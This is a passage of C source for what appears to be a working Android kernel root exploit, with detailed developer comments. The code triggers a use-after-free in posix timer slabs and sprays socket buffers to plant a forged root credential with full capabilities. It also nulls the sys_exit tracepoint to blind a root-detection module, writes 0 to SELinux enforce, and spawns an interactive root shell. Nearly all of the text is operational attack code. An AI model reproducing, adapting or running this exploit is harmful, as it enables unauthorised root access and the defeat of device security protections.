 * to tag any task that acquires min(uid,euid,suid,fsuid)==0 and kills it from
 * its sys_exit probe.  The 98260 credential switch happens on a kworker, so
 * the module load itself is exempt; what dies is the *userspace* root child
 * that later forks.  One NULL store to __tracepoint_sys_exit.funcs disables
 * every sys_exit probe for the rest of this boot, without touching any task
 * field.  Doing only this was verified end-to-end on a 6.6.89 build; the
 * two extra writes were not verified on any build.
 *
 * Fail-closed caveat: 98260 gives us an arbitrary *write*, not a read, so unlike
 * the LKM we cannot read back tp->name to confirm the layout before writing. The
 * TP_FUNCS_OFF choice is therefore verified offline only -- twice, from BTF and
 * from the Image itself (the qword at +0x00 resolves to the literal string
 * "sys_exit", and the funcs slot is the only NULL callback).  Re-derive it per
 * build: the member list grows between releases (6.6 inserted `probestub` before
 * `regfunc`, moving funcs from +0x40 to +0x48).  A wrong offset here would
 * corrupt an unrelated kernel pointer, so this is the one place in the chain
 * where an offset error is not merely "the plant missed".
 */
static int defeat_vr(unsigned long long task, unsigned char *raw)
{
    (void)task;
    (void)raw;

    if (!g_slide)
    {
        logf("[-] vr: no KASLR slide for sys_exit.funcs\n");
        return -1;
    }
    logf("[+] vr: nulling __tracepoint_sys_exit.funcs\n");
    g_rel_mode = 1;
    g_rel_static = TP_STATIC;
    g_rel_off = TP_FUNCS_OFF;
    if (stage_write_retry(0, 0, "vr_sys_exit_funcs", raw, 3, NULL))
    {
        logf("[-] vr: sys_exit.funcs write failed\n");
        g_rel_mode = 0;
        return -1;
    }
    g_rel_mode = 0;
    logf("[+] vr: sys_exit probe list neutralized\n");
    return 0;
}


#define SPRAY_THREADS 8
#define SPRAY_SOCKS 3072
#define SPRAY_PRE 2000
#define SPRAY_POST 10000
static _Atomic int g_burst, g_burst2, g_stop_spray;
static int g_pool[SPRAY_SOCKS][2];
static int g_pool_n;
static int g_rawfd[8] = {-1, -1, -1, -1, -1, -1, -1, -1};
static _Atomic int g_spray_tids[SPRAY_THREADS];

struct spray_arg
{
    unsigned char *payload;
    int sock_first, sock_count, cpu, idx;
};

static void ensure_pool(void)
{
    int snd = 16 << 20;

    if (g_pool_n)
        return;
    for (int i = 0; i < SPRAY_SOCKS; i++)
    {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
            break;
        setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        g_pool_n++;
    }
    if (!g_pool_n)
        park_forever("no spray sockets");
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), "%s/per_cpu/cpu%d/trace_pipe_raw", g_trbuf, cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * A page_alloc for the victim pfn is only a hit if one of our spray threads
 * performed it.  A system allocation can take the freed page first; reaping
 * that node would treat the system page contents as an rb_node and panic.
 */
static int scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        int pid;

        if (u64(b, i) != pfn || (int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        pid = (int)u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&g_spray_tids[j]))
                return 1;
    }
    return 0;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(a->cpu);
    while (!atomic_load(&g_burst) && !atomic_load(&g_stop_spray))
        sched_yield();
    /* Phase 1 runs before the target execs; it catches an early free. */
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)send(g_pool[k][0], a->payload, SOCKBUF, MSG_DONTWAIT);
        w++;
        if ((w & 0x1f) == 0)
            usleep(100);
    }
    /* Phase 2 is released when the parent sees the victim page free. */
    while (!atomic_load(&g_burst2) && !atomic_load(&g_stop_spray))
        sched_yield();
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE + SPRAY_POST)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)send(g_pool[k][0], a->payload, SOCKBUF, MSG_DONTWAIT);
        w++;
        if ((w & 0x1f) == 0)
            usleep(20);
    }
    return NULL;
}

/* T and its VM helpers live in a private process group. PDEATHSIG is wrong
 * here: the creating thread can die during execve while the helpers must keep
 * racing. The controller cleans the whole group only after T reaches a terminal
 * plant state. */
static void kill_target_group(pid_t target)
{
    if (target > 0)
        (void)!kill(-target, SIGKILL);
}
static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    int ready_p[2], ack_p[2], tid_p[2], timer_go[2];
    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T == 0)
    {
        if (setpgid(0, 0))
            _exit(116);
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    close(timer_go[0]);
    g_timer_go_w = timer_go[1];
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        kill_target_group(T);
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] exec tid not received\n");

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = read_cpu(g_cpu, raw, 48u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;
    /* active-object count of posix_timers_cache taken before the victim's
     * timers are released; drives the PCP reclaim path. */
    long slab_base = -1;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        kill_target_group(T);
        logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        return;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base)
            base = g_base;
        if (!base || base < 0xffffff0000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            kill_target_group(T);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            return;
        }
        g_base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        kill_target_group(T);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        return;
    }
    V = kept[VICTIM_IDX];
    vslab = V & ~0x1fffULL;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~0x1fffULL) == vslab)
            slab_own++;
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    g_slide = site0 - (g_timer_site_kind ? STATIC_TIMER_SITE_2 : STATIC_TIMER_SITE);
    if (g_rel_mode)
        target = g_rel_static + g_slide + g_rel_off;

    {
        size_t off = (size_t)((V & 0x1fff) + g_lay.timer_node_off);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            kill_target_group(T);
            return;
        }
        if (mode == 2)
        {
            unsigned long long page = V & ~0x1fffULL;
            unsigned long long *c = (unsigned long long *)(payload + off);
            size_t blob = 0, cand[] = {0x1f00, 0x1000, 0x1800, 0x800,
                                       0x100, 0x0};
            int fit = 0;

            if (off + g_lay.cred_size > 0x2000)
            {
                logf("[-] plant%d fake cred spills off=%#zx; retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                kill_target_group(T);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > 0x2000)
                    continue;
                if (b + 0x40 <= off || off + g_lay.cred_size <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                kill_target_group(T);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
#define LAY_WRITE(field, value)\
    do\
    {\
        if (g_lay.field != LAY_NONE)\
            *(unsigned long long *)(payload + off + g_lay.field) = (value);\
    } while (0)

/* A 4-byte id or the securebits word; a field the kernel does not have is
 * left alone instead of being written with a neighbouring value. */
#define LAY_ZERO4(field)\
    do\
    {\
        if (g_lay.field != LAY_NONE)\
            *(unsigned int *)(payload + off + g_lay.field) = 0;\
    } while (0)

            build_payload(payload, off, V + g_lay.timer_node_off, target);
            /*
             * The first 24 bytes of the fake cred are the fake rb_node:
             *
             *   c[0] 0x00  __rb_parent_color   <- the node address
             *   c[1] 0x08  rb_right             <- dirtied by rb_erase
             *   c[2] 0x10  rb_left              <- holds the write target
             *
             * so uid/gid and suid/sgid keep whatever the erase leaves there.
             * The later fake_uid and fake_euid zero plants repair exactly
             * those two words.  Every other id and the securebits word are
             * cleared here, at the offsets the running kernel reports.  With
             * the 0xb8 byte struct cred of this device that is
             *
             *   euid 0x18  egid 0x1c  fsuid 0x20  fsgid 0x24  securebits 0x28
             *
             * with the capability words at 0x2c..0x4c.  securebits has to
             * end up zero: FULLCAP written over it sets SECBIT_NOROOT and
             * the child then looks like uid 0 while holding no capability
             * at all.
             */
            LAY_ZERO4(euid_off);
            LAY_ZERO4(egid_off);
            LAY_ZERO4(fsuid_off);
            LAY_ZERO4(fsgid_off);
            LAY_ZERO4(securebits_off);
            /* The cap words and the refcounted sub-objects move between
             * between builds; this image keeps them 8-byte aligned at 0x2c..0x4c.
             * Writing one word early leaves cap_inheritable invalid and
             * execve() returns EINVAL before ksud can run, so re-derive these
             * from BTF for every new build rather than copying them over. */
            /* The capability words and the refcounted sub-objects move
             * between builds.  Each one is written at the offset the
             * running kernel reports; a field this kernel does not have is
             * not written at all. */
            LAY_WRITE(cap_inh, FULLCAP);
            LAY_WRITE(cap_perm, FULLCAP);
            LAY_WRITE(cap_eff, FULLCAP);
            LAY_WRITE(cap_bset, FULLCAP);
            LAY_WRITE(cap_amb, FULLCAP);
            LAY_WRITE(security_off, page + blob);
            LAY_WRITE(user_off, ROOT_USER_STATIC + g_slide);
            LAY_WRITE(userns_off, INIT_USER_NS_STATIC + g_slide);
            LAY_WRITE(ucounts_off, INIT_UCOUNTS_STATIC + g_slide);
            LAY_WRITE(group_off, INIT_GROUPS_STATIC + g_slide);
            *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF) =
                SELINUX_SID_KERNEL;
            *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF + 4) =
                SELINUX_SID_KERNEL;
            logf("[+] plant%d fake cred off=%#zx blob=%#zx sec=%#llx\n",
                 tag, off, blob, page + blob);
        }
        else
        {
            build_payload(payload, off, 0, target);
        }
        slab_usage("pre-exec");
        logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx "
             "recs=%d slab_own=%d/32 base=%#llx\n",
             tag, V, V + g_lay.timer_node_off, pfn, slab_pfn, g_slide, nrec, slab_own,
             g_base);
    }

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    {
        int per = g_pool_n / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            pthread_create(&th[i], NULL, spray_thread, &args[i]);
        }
    }
    /*
     * Release the race without spray CPU contention; V is already captured,
     * so the burst can start immediately after the zombie appears.
     */
    logf("[+] plant%d spray threads up\n", tag);
    slab_base = slab_active();
    logf("[+] plant%d slab_active=%ld\n", tag, slab_base);
    if (g_timer_go_w >= 0)
    {
        if (write(g_timer_go_w, "x", 1) != 1)
            logf("[-] timer go failed\n");
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }
    logf("[+] plant%d go sent, waiting zombie\n", tag);

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        logf("[-] plant%d no zombie; holding child\n", tag);
        kill_target_group(T);
        g_held++;
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
         tag, T, etid, si.si_code, si.si_status);
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry. */
            waitpid(T, &st, 0);
            kill_target_group(T);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        kill_target_group(T);
        g_held++;
        return;
    }
    atomic_store(&g_burst, 1);
    /*
     * Phase 1 is already spraying.  When the victim page is freed, release
     * phase 2 immediately; detecting the free before the allocation would
     * otherwise leave the page to the next caller.
     */
    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 15000)
    {
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            if (scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            {
                hit = 1;
            }
            else if (!free_seen &&
                     scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                atomic_store(&g_burst2, 1);
            }
        }
        /*
         * Phase 2 has to start only once the victim's slab page is really
         * back in the allocator, otherwise the spray races the free and the
         * page is lost to somebody else.  Two ways to learn about it:
         *
         *  - a normal kernel emits mm_page_free for the discarded slab page;
         *  - a PCP kernel keeps order-1 slab pages on the per-CPU lists and
         *    emits nothing, so the only observable is /proc/slabinfo showing
         *    the posix_timers_cache active count drop.
         *
         * Accept whichever arrives first, and keep a bounded fallback so a
         * missing signal cannot wedge the plant forever.
         */
        if (!free_seen)
        {
            long act = slab_active();

            if (slab_base > 0 && act > 0 && act < slab_base - 2000)
            {
                free_seen = 1;
                logf("[+] plant%d pcp reclaim go (slab %ld -> %ld)\n",
                     tag, slab_base, act);
                atomic_store(&g_burst2, 1);
            }
            else if (now_ms() - t1 > 5000)
            {
                logf("[+] plant%d reclaim fallback after %ldms\n",
                     tag, now_ms() - t1);
                atomic_store(&g_burst2, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0 && scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            hit = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms\n",
         tag, free_seen, hit, now_ms() - t1);
    if (!hit)
    {
        logf("[-] plant%d burst missed; holding zombie\n", tag);
        kill_target_group(T);
        g_held++;
        return;
    }

    usleep(1000);
    int st = 0;
    waitpid(T, &st, 0);
    kill_target_group(T);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->A = V + g_lay.timer_node_off;
    res->ok = 1;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : "zero", target);
    free(payload);
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = g_full_shell ? "fullshell" :
                                     (shell_mode ? "shell" :
                                      (g_diag ? "diag" :
                                       (g_fake_stage ? "fake" : "verify")));
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)cmode, NULL};
                char *const ep[] = {(char *)"PATH=/system/bin:/system/xbin", NULL};

                execve("/proc/self/exe", av, ep);
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task);
        }
        if (R && (!g_fake_stage || task))
        {
            struct pollfd pf = {.fd = st[0], .events = POLLIN};

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO)
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                     "recs=%d task=%#llx task_recs=%d\n",
                     attempt, p, R, site & 0x1fffff, c, task, tc);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                *task_out = task;
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

/*
 * The diagnostics that touch the filesystem.
 *
 * They run *after* the report has already gone out over the pipe.  The
 * child carries a forged cred, so every file operation it makes goes
 * through the LSM and through the cred's sub-objects.  If one of those
 * operations takes the process down, the parent still has the report and
 * the run is not lost - which is exactly what happened when these two
 * blocks sat in front of the report write.
 */
static void child_dump_diag(const struct child_report *rep)
{
    {
        int rf = open("/data/local/tmp/child_report.bin",
                      O_WRONLY | O_CREAT | O_TRUNC, 0644);

        if (rf >= 0)
        {
            (void)write(rf, rep, sizeof(*rep));
            close(rf);
        }
        else
            logf("[childdiag] open child_report.bin failed errno=%d\n", errno);
    }
    {
        FILE *f = fopen("/proc/self/status", "r");
        char ln[256];
        FILE *sf = fopen("/data/local/tmp/child_status.txt", "w");

        if (f)
        {
            while (fgets(ln, sizeof(ln), f))
                if (!strncmp(ln, "Uid:", 4) || !strncmp(ln, "Gid:", 4) ||
                    !strncmp(ln, "Cap", 3) || !strncmp(ln, "Seccomp:", 8))
                {
                    logf("[child] %s", ln);
                    if (sf)
                        fputs(ln, sf);
                }
            fclose(f);
        }
        else
            logf("[childdiag] open /proc/self/status failed errno=%d\n", errno);
        if (sf)
            fclose(sf);
    }
}

static int wait_child_main(const char *mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    pin(g_cpu);
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
        _exit(131);
    close(3);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    logf("[child] woke uid=%d euid=%d mode=%s\n", rep.uid, rep.euid, mode);
    if (rep.uid != 0)
    {
        rep.setuid_ret = -1;
        /* The parent's gate reads setuid_ret/reuid, so fill in what was
         * actually observed instead of leaving the memset zeros there: a
         * report of "uid=0, euid=2000, setuid=0, reuid=0" would otherwise
         * look like success. */
        rep.reuid = (int)syscall(SYS_geteuid);
        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[-] child uid is not 0: cred write did not land\n");
        _exit(3);
    }

    if (!strcmp(mode, "fake") || !strcmp(mode, "diag") ||
        !strcmp(mode, "fullshell"))
    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};
        int st = 0;
        pid_t w;
        int fl = 0;
        int ef = 0;
        logf("[childdiag] uid=%d euid=%d\n", rep.uid, rep.euid);
        /*
         * The report goes out first.  Everything below it - the selinux
         * write, the worker - can still take this process down with a
         * signal, and the parent needs to know that the cred landed
         * before that happens.
         */
        errno = 0;
        {
            ssize_t rw = write(4, &rep, sizeof(rep));
            int re = errno;

            logf("[childdiag] write_report=%zd errno=%d\n", rw, re);
            if (rw == (ssize_t)sizeof(rep))
                fl |= 2;
        }
        /* The filesystem diagnostics come after the report, never before. */
        child_dump_diag(&rep);
        {
            int sf = open("/sys/fs/selinux/enforce", O_WRONLY);

            logf("[childdiag] open_enforce fd=%d errno=%d\n", sf, sf < 0 ? errno : 0);
            if (sf >= 0)
            {
                ssize_t sn = write(sf, "0", 1);

                logf("[childdiag] write_enforce=%zd errno=%d\n", sn, sn < 0 ? errno : 0);
                if (sn == 1)
                    fl |= 1;
                close(sf);
            }
            else
                ef = errno & 0x3f;
        }
        logf("[fake] child uid=%d euid=%d; forking worker\n",
             rep.uid, rep.euid);
        w = fork();
        if (w == 0)
        {
            if (!strcmp(mode, "fullshell"))
            {
                char *const av[] = {(char *)"sh", (char *)"-i", NULL};

                logf("[fullshell] uid=%d euid=%d; exec sh -i with fake-cred caps\n",
                     getuid(), geteuid());
                errno = 0;
                execve("/system/bin/sh", av, envp);
                logf("[-] fullshell exec failed errno=%d\n", errno);
                _exit(127);
            }

            char *const av[] = {(char *)"sh",
                                (char *)"/data/local/tmp/ksu_stage.sh", NULL};

            /*
             * Normalize here and not in the child.  The child's
             * task->cred is the forged one while task->real_cred is
             * still the original, and commit_creds() has
             * BUG_ON(task->cred != task->real_cred) - a setuid in the
             * child takes the whole kernel down.  fork() ran
             * copy_creds(), so this worker's cred == real_cred and the
             * setuid below is safe.  The result goes back over the pipe.
             */
            {
                long sg, su;
                uid_t ru = 0, eu = 0, suid = 0;

                errno = 0;
                sg = syscall(SYS_setresgid, 0, 0, 0);
                logf("[fake] worker setresgid(0)=%ld errno=%d\n", sg, errno);
                errno = 0;
                su = syscall(SYS_setuid, 0);
                rep.setuid_ret = (int)su;
                rep.setuid_errno = errno;
                getresuid(&ru, &eu, &suid);
                rep.ruid = (int)ru;
                rep.reuid = (int)eu;
                rep.rsuid = (int)suid;
                (void)write(4, &rep, sizeof(rep));
                close(4);
                logf("[fake] worker setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                     rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid,
                     rep.rsuid);
            }
            errno = 0;
            execve("/system/bin/sh", av, envp);
            {
                int exec_errno = errno;
                int script_access = access("/data/local/tmp/ksu_stage.sh", X_OK);
                int script_errno = script_access < 0 ? errno : 0;

                logf("[childdiag] worker_exec errno=%d script_access=%d script_errno=%d\n",
                     exec_errno, script_access, script_errno);
                errno = exec_errno;
            }
            _exit(127);
        }
        if (w > 0)
            waitpid(w, &st, 0);
        close(4);
        logf("[fake] worker exit=%#x flags=%d errno=%d\n", st, fl, ef);
        _exit(0x40 | fl | ef | ((st & 0xff) << 8));
    }

    /*
     * Plant 1 zeroes uid+gid only; egid is still 2000.  If it stays that way
     * across execve(), cap_bprm's setgid downgrade intersects permitted with
     * the old (empty) set and the expanded bset never becomes effective.
     */
    errno = 0;
    {
        long sg = syscall(SYS_setresgid, 0, 0, 0);

        logf("[child] setresgid(0)=%ld errno=%d\n", sg, errno);
    }
    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    /* The report to the files, now with the setuid result in it. */
    child_dump_diag(&rep);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0)
    {
        logf("[-] setuid(0) failed; not running a shell\n");
        _exit(4);
    }

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};

        if (!strcmp(mode, "shell"))
        {
            char *const av[] = {(char *)"sh", (char *)"-i", NULL};

            execve("/system/bin/sh", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; cat /proc/self/attr/current 2>/dev/null; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}


/* 安全探测：只 fork/创建定时器并读 trace，打印真实分配调用点，不触发 UAF */
static void dump_sites(void)
{
    unsigned char *raw = malloc(48u << 20);
    if (!raw) { logf("[-] alloc failed\n"); return; }
    enable_events();
    kick_rss();
    usleep(50000);
    if (discover_page_types(raw) != 0) { logf("[-] discover failed\n"); return; }
    logf("[sites] page_alloc=%d page_free=%d\n", g_t_page_alloc, g_t_page_free);
    prefill_timers(64);
    trace_start();
    pid_t p = fork();
    if (p == 0) {
        for (int i = 0; i < 64; i++) {
            timer_t t;
            timer_create(CLOCK_PROCESS_CPUTIME_ID, NULL, &t);
        }
        _exit(0);
    }
    waitpid(p, NULL, 0);
    trace_stop();
    long n = read_cpu(g_cpu, raw, 48u << 20);
    logf("[sites] trace bytes=%ld\n", n);
    int nt = 0, nk = 0;
    if (n > 0) {
        for (size_t i = 8; i + 32 <= (size_t)n; i += 4) {
            unsigned long long site = u64(raw, i);
            unsigned long long ptr = u64(raw, i + 8);
            unsigned long long req = u64(raw, i + 16);
            unsigned long long alc = u64(raw, i + 24);
            if (!is_kernel_ptr(ptr) || !is_kernel_ptr(site))
                continue;
            if (req == TIMER_ALLOC && alc == TIMER_ALLOC && nt < 6) {
                logf("[site] timer low=%#llx addr=%#llx\n", site & 0x1fffff, ptr);
                nt++;
            } else if (nk < 60 && req > 0) {
                logf("[rec] low=%#llx req=%#llx alloc=%#llx ptr=%#llx\n",
                     site & 0x1fffff, req, alc, ptr);
                nk++;
            }
        }
    }
    free(raw);
}

/* ======================== preflight ======================== */

/*
 * A read-only self check that runs before the exploit is attempted.
 *
 * It never writes to a kernel object: it only reads /proc/kallsyms,
 * /proc/slabinfo and the ftrace ring, and it fires a handful of
 * timer_create() calls inside a child process so the real allocation call
 * site can be observed.  Nothing here can panic the kernel and nothing is
 * left behind.
 *
